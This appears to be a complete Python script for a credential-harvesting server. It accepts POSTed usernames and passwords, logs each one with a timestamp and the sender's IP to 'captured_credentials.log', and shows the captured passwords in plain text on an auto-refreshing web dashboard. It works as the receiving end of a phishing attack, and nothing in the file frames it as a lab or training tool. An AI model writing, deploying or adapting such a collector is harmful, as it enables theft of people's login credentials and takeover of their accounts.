import html
import json
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

LOG_FILE = Path(__file__).resolve().parent / "captured_credentials.log"
FIELDS = ("timestamp", "username", "password", "source_ip")


def captures():
    if not LOG_FILE.exists():
        return []
    return [json.loads(l) for l in LOG_FILE.read_text().splitlines() if l.strip()]


def render_page():
    rows = list(reversed(captures()))
    trs = "".join(
        "<tr>" + "".join(f"<td>{html.escape(str(c.get(k, '')))}</td>" for k in FIELDS) + "</tr>"
        for c in rows
    )
    return (
        "<!doctype html><meta charset=utf-8><meta http-equiv=refresh content=2>"
        "<title>Captures</title>"
        "<style>table{border-collapse:collapse}td,th{border:1px solid #ccc;padding:6px 10px}</style>"
        f"<h2>Captured credentials ({len(rows)})</h2>"
        f"<table><tr><th>Date</th><th>User</th><th>Password</th><th>IP</th></tr>{trs}</table>"
    ).encode()


class CaptureHandler(BaseHTTPRequestHandler):
    def _reply(self, body, content_type="application/json"):
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = json.loads(self.rfile.read(length) or b"{}")
        record = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "username": data.get("username", ""),
            "password": data.get("password", ""),
            "source_ip": self.client_address[0],
        }
        print(f"[CAPTURED] {record}")
        with LOG_FILE.open("a", encoding="utf-8") as f:
            f.write(json.dumps(record) + "\n")
        self._reply(b'{"status": "ok"}')

    def do_GET(self):
        if self.path == "/":
            self._reply(render_page(), "text/html; charset=utf-8")
        else:
            self._reply(b'{"status": "alive"}')

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    port = 8080
    print(f"Web UI: http://127.0.0.1:{port}/")
    print(f"Log file: {LOG_FILE}")
    HTTPServer(("0.0.0.0", port), CaptureHandler).serve_forever()
